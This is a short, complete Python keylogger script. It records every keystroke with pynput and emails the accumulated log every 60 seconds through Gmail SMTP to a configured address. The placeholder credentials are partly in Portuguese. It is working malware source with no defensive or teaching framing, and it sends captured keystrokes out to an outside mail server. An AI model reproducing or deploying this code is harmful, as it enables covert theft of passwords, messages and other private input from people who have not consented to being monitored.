from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer


# Configs
EMAIL_ADDRESS = 'endereçodemail@gmail.com'
EMAIL_DESTINATION = 'endereçodemail@gmail.com'
EMAIL_PASSWORD = 'xxxx xxxx xxxx xxxx'  # Replace with your email password or app password

log = ""  # Global log variable

def send_email():
    global log
    msg = MIMEText(log)
    msg['Subject'] = 'Keylogger Log'
    msg['From'] = EMAIL_ADDRESS
    msg['To'] = EMAIL_DESTINATION

    try:
        with smtplib.SMTP('smtp.gmail.com', 587) as server:
            server.starttls()
            server.login(EMAIL_ADDRESS, EMAIL_PASSWORD)
            server.send_message(msg)
            print("Email sent successfully.")
    except Exception as e:
        print(f"Failed to send email: {e}")

    log = ""  # Clear the log after sending the email
    Timer(60, send_email).start()  # Send email every 60 seconds

def on_press(key):
    global log
    try:
        log += key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.backspace:
            log = log[:-1]  # Remove the last character from the log
        else:
            pass  # Ignore other special keys

# Start the keylogger
send_email()  # Start sending emails
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
                    